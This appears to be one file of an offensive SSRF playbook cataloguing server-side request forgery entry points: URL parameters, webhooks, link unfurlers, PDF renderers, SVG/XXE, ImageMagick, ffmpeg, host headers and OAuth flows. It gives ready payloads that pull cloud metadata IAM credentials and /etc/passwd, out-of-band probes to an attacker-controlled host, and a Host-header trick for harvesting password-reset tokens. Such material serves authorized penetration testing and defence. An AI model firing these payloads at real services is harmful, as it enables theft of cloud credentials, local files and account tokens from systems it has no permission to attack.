# Injection Points & Entry Vectors

Where SSRF hides. For each vector: how to spot it, how to exploit it, and the gotchas.
**Any feature that takes a URL, hostname, or document and does something server-side
with it is a candidate** — and many that don't *look* like they take a URL still fetch
one (XML, SVG, media files, OAuth). Map these first; the technique catalog (`03`) is how
you weaponize whichever one fires.

Probe discipline: send `http://‹ID›.‹your-collab›/‹vector-tag›` (unique tag per vector)
so a callback tells you *exactly* which field reached the HTTP client. See `07`.

---

## §1 — Obvious URL/host parameters

The classic sink: a parameter whose value is fetched.

- **Names to grep for:** `url`, `uri`, `link`, `src`, `source`, `dest`, `redirect`,
  `redirect_uri`, `return`, `returnTo`, `next`, `continue`, `data`, `reference`, `site`,
  `html`, `path`, `feed`, `host`, `port`, `to`, `out`, `view`, `dir`, `show`, `file`,
  `document`, `image`, `img`, `image_url`, `avatar`, `upload`, `proxy`, `fetch`,
  `callback`, `webhook`, `api`, `endpoint`, `target`, `load`, `preview`, `remote`.
- **Also in:** JSON/XML body fields, path segments (`/proxy/http://…`), and base64/JSON-
  wrapped values (decode, inject, re-encode).
- **Exploit:** point at OOB → metadata → internal. If only a *host* or only a *path* is
  controlled, you still control part of the URL — combine with parser confusion (`05`).

## §2 — Partial-URL / "the app builds the URL" sinks

You control only a piece: a hostname, a path, a port, a subdomain, an ID that becomes
part of an internal URL.

- **Host-only** (`https://FIXED/api/{yourhost}` or `https://{yourhost}/fixed`): set it to
  an internal host or `169.254.169.254`; if a scheme/suffix is appended, use fragment/
  parser tricks (`05`).
- **Path-only** (`https://internal-fixed{yourpath}`): path traversal `/..%2f..%2f` to
  reach other internal endpoints; sometimes `@` in the path flips the host (`05`).
- **Scheme fixed to `https://`:** redirect-downgrade or a host that you control which
  302s to `http://`/`gopher://` (`05`).

## §3 — Webhooks & user-configurable callbacks ★

High-value: the app is *designed* to call a URL you give it, often with method, headers,
and body you also control — which defeats IMDSv2's `PUT`-token requirement (`04`).

- **Where:** "add webhook", CI/CD post-build hooks, payment/IPN callbacks, Slack/Teams
  integrations, "test connection", SSO/SCIM endpoints, notification URLs, OAuth
  `redirect_uri` registration, RSS/Atom feed URLs, `sourceUrl`/`importUrl`.
- **Exploit:** point at internal services / metadata. If the UI blocks internal hosts,
  bypass with rebinding/redirect (`05`). Webhook "test" buttons often fetch synchronously
  and **return the response or an error** → in-band or semi-blind.
- ⚑ If you control request method + headers, you can satisfy IMDSv2
  (`PUT /latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds`) — see `04` §AWS.

## §4 — Link previews / unfurlers / OpenGraph ★

Chat, social, ticketing, and CMS apps fetch a pasted link to render a preview (title,
description, thumbnail). Server-side fetch, usually **blind or semi-blind**.

- **Where:** chat message boxes, comment fields, "paste a link", bookmark/reader
  features, OG-based card generators.
- **Exploit:** paste `http://169.254.169.254/latest/meta-data/` or an internal URL;
  harvest the leaked **title/description/image** fields — host a page whose `<title>`/OG
  tags *become* your exfil channel for a partial read (`01` §3). The thumbnail-fetch is a
  second SSRF (fetches the `og:image`), often with a different client.
- ⚑ Unfurlers frequently follow redirects and fetch sub-resources (favicon, `og:image`),
  each a separate bypass opportunity.

## §5 — HTML-to-PDF / HTML-to-image renderers ★

If user input (even indirectly) lands in HTML that a server renders to PDF/PNG, you get
SSRF via any resource-loading tag. Often **in-band** (the fetched content is drawn into
the PDF). Guide: Intigriti,
[Exploiting PDF generators](https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-pdf-generators-a-complete-guide-to-finding-ssrf-vulnerabilities-in-pdf-generators).

- **In-band read (content drawn into the output):**
  ```html
  <iframe src="http://169.254.169.254/latest/meta-data/" width="1000" height="1000"></iframe>
  <iframe src="file:///etc/passwd" width="1000" height="1000"></iframe>
  <embed src="http://127.0.0.1/" />
  <script>fetch('http://127.0.0.1/').then(r=>r.text()).then(t=>document.write(t))</script>
  <script>var x=new XMLHttpRequest();x.onload=()=>document.write(x.responseText);x.open('GET','http://169.254.169.254/latest/meta-data/iam/security-credentials/');x.send()</script>
  ```
- **Blind detection tags** (point at OAST, watch DNS/HTTP):
  ```html
  <img src="http://‹ID›.‹collab›/img">
  <link rel="stylesheet" href="http://‹ID›.‹collab›/css">
  <script src="http://‹ID›.‹collab›/js"></script>
  <base href="http://‹ID›.‹collab›/">
  <meta http-equiv="refresh" content="0;url=http://‹ID›.‹collab›/">
  <input type="image" src="http://‹ID›.‹collab›/">
  <video src="http://‹ID›.‹collab›/"><audio src="http://‹ID›.‹collab›/">
  <object data="http://‹ID›.‹collab›/"><table background="http://‹ID›.‹collab›/">
  <style>@import url("http://‹ID›.‹collab›/");body{background:url("http://‹ID›.‹collab›/bg")}</style>
  ```
- **Libraries & gotchas:** **wkhtmltopdf** (`--disable-local-file-access` sometimes off →
  `file://` read), **WeasyPrint** (CVE-2024-28184 local file read), **Puppeteer / headless
  Chrome / Chromium** (JS runs → `fetch`/XHR SSRF), **Prince**, **PhantomJS**, **dompdf**
  (its `@font-face`/`<img>` have had SSRF+phar bugs). Serverless PDF jobs (Lambda/Cloud
  Run) expose metadata → cloud creds. Recent: **Stirling-PDF** URL-to-PDF SSRF
  (CVE-2026-71270), **Pandoc** HTML→PDF iframe SSRF (CVE-2025-51591).
- ⚑ If `<script>` is stripped, use resource tags; if local-file is disabled, pivot to
  internal HTTP services and metadata.

## §6 — SVG / XML processors ★

SVG is XML; XML parsers fetch external entities and DTDs. Two distinct bugs here.

- **SVG with remote refs** (uploaded avatar/image, or SVG→PNG rasterizer):
  ```xml
  <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
    <image xlink:href="http://169.254.169.254/latest/meta-data/" width="1000" height="1000"/>
  </svg>
  <svg><use href="http://‹ID›.‹collab›/x"/></svg>
  <svg><feImage xlink:href="http://‹ID›.‹collab›/x"/></svg>
  ```
- **XXE → SSRF** (any XML entry: SOAP, SAML, DOCX/XLSX/SVG, `Content-Type: application/
  xml`, RSS):
  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE r [ <!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
  <r>&x;</r>
  <!-- blind / param-entity OOB variant: -->
  <!DOCTYPE r [ <!ENTITY % p SYSTEM "http://‹ID›.‹collab›/x"> %p; ]>
  ```
  See the `xxe` skill for full entity mechanics; here it's a vehicle to the metadata IP.
- ⚑ Even when direct file read via XXE is blocked, the **DTD/entity fetch** is SSRF — use
  it to hit metadata/internal and exfiltrate via parameter entities.

## §7 — Media processors (ImageMagick / ffmpeg / Ghostscript / libraw) ★

Image/video pipelines parse attacker files and often fetch URLs or read files.

- **ImageMagick** — MVG/MSL and the `url:`/`https:`/`ephemeral:`/`msl:` coders:
  ```
  # upload as x.svg / x.mvg
  push graphic-context
  viewbox 0 0 640 480
  image over 0,0 0,0 'url:http://169.254.169.254/latest/meta-data/'
  pop graphic-context
  # MSL that reads a local file and writes it where you can retrieve it:
  <?xml version="1.0"?><image><read filename="http://‹ID›.‹collab›/x"/></image>
  ```
  (The ImageTragick family: CVE-2016-3714 and relatives; also `label:@/etc/passwd`,
  `caption:@…` local-file includes, and the `-write` delegate SSRF.)
- **ffmpeg** — HLS/playlist & concat demuxers fetch and read:
  ```
  # malicious .m3u8 / .avi that pulls an internal URL or local file
  #EXTM3U
  #EXT-X-MEDIA-SEQUENCE:0
  #EXTINF:1.0
  http://169.254.169.254/latest/meta-data/
  # "GEL/GIF" concat or the `concat:` + `subfile:` tricks read arbitrary files into the output frames
  ```
  (SSRF + local file disclosure into the transcoded output; classic in video-upload
  features.)
- **Ghostscript / PostScript** (PDF/EPS thumbnailing): `(%pipe%…)`/`.libfile`/`run` have
  yielded SSRF+RCE (CVE-2018-16509, CVE-2023-36664); any EPS/PDF thumbnail path is suspect.
- **libraw / exiftool / Office converters** — metadata/XMP and embedded refs can trigger
  fetches.
- ⚑ The output (thumbnail/transcoded media) often *contains* the fetched/read data → a
  semi-blind read channel.

## §8 — File-import-by-URL / proxy / fetch endpoints

Features that ingest a remote resource on your behalf.

- **Where:** "import from URL", avatar/image-by-URL, "upload from link", cloud-storage
  import, RSS/feed importers, `wget`-style fetchers, image-resize/CDN proxies
  (`/resize?url=`, `/_next/image?url=`, `/cdn-cgi/image/…`), API gateways and literal
  `/proxy?url=` endpoints, SSO metadata URL imports, OpenAPI/Swagger "import from URL".
- **Exploit:** straightforward in-band read if the imported content is shown/stored and
  retrievable; otherwise blind. Image proxies are **everywhere** and frequently miss
  internal-IP checks.

## §9 — Host / forwarded / routing headers

The backend trusts a header to build an internal request or routing decision.

- **Headers:** `Host`, `X-Forwarded-Host`, `X-Forwarded-For`, `X-Forwarded-Server`,
  `X-Host`, `X-Original-URL`, `X-Rewrite-URL`, `Forwarded`, `X-Real-IP`, `Referer`,
  `True-Client-IP`, `CF-Connecting-IP`.
- **Exploit:** password-reset/link generation that reflects `Host` → poisons the reset
  link to your host (collect tokens). Reverse proxies / service meshes that route by `Host`
  or `X-Forwarded-Host` to an upstream → point to an internal/metadata upstream.
  `X-Forwarded-For: 127.0.0.1` can also unlock internal-only admin paths (not SSRF per se
  but a frequent chain). See also web-cache poisoning for `Host`-reflection.

## §10 — OAuth / OIDC / SSO: redirect_uri, JWKS, request_uri ★

Auth flows fetch URLs server-side — a rich, under-tested SSRF surface.

- **`request_uri` (OIDC):** the IdP/RP fetches the URL to load a request object →
  straight SSRF. Point at internal/metadata.
- **JWKS / `jwks_uri` / OIDC discovery (`.well-known/openid-configuration`):** if a
  client/RP fetches a configurable JWKS or issuer URL, you control a server-side fetch
  (and sometimes the signing keys → auth bypass).
- **SAML metadata URL / `AssertionConsumerServiceURL`:** metadata-by-URL import is SSRF.
- **Dynamic client registration (`redirect_uris`, `logout_uri`, `sector_identifier_uri`):**
  servers that fetch `sector_identifier_uri` server-side = SSRF.
- ⚑ These often run on the auth server (high-value network position) and accept arbitrary
  hosts because "it's just fetching config."

## §11 — Document & data-format generators / parsers

- **DOCX/XLSX/PPTX**: OOXML relationships and external-data connections fetch URLs
  (`<Relationship Target="http://…" TargetMode="External">`, external workbook links).
- **PDF form / XFA**: `SubmitForm`/`GoToR`/`URI` actions and remote resources.
- **Markdown/RST → HTML/PDF**: raw-HTML or image syntax reintroduces §5 vectors.
- **CSV/spreadsheet import with `=IMPORTXML()`/`WEBSERVICE()`** on the server side.
- **RSS/Atom/XML sitemap ingestion**, **OPML import**, **iCal/ICS feed URLs**.

## §12 — Protocol-level & misc

- **PDF/word "insert from URL"**, **thumbnail services**, **URL health-checkers/monitors**
  ("is my site up?"), **screenshot-as-a-service**, **favicon fetchers**, **analytics
  pixel validators**, **email-tracking/open-pixel validators**, **SSRF in Prometheus/
  Grafana datasource URLs**, **Elasticsearch/Kibana remote reindex-from-URL**.
- **WebSocket/SSE upstream URLs**, **GraphQL `@export`/schema-stitching remote URLs**,
  **gRPC-gateway transcoding targets**.

---

## Picking the technique once you've found a point

| Vector gives you… | Go to |
|---|---|
| Full URL control, in-band | `03` §A/§D + `04` (metadata) + `06` (schemes) |
| Only host/path/partial | `05` parser confusion + `03` §B |
| Blocked by allowlist/WAF | `05` (IP encoding → parser → redirect → rebinding) |
| Blind (OOB only) | `07` (port scan, oracles) + `06` (gopher RCE) |
| Semi-blind field/error leak | `01` §3 + `07` (error/field oracles) |
| A renderer/parser (PDF/SVG/media) | §5–§7 above + `06` for `file://` |
| Header-based | `02` §9 + web-cache/auth chains |
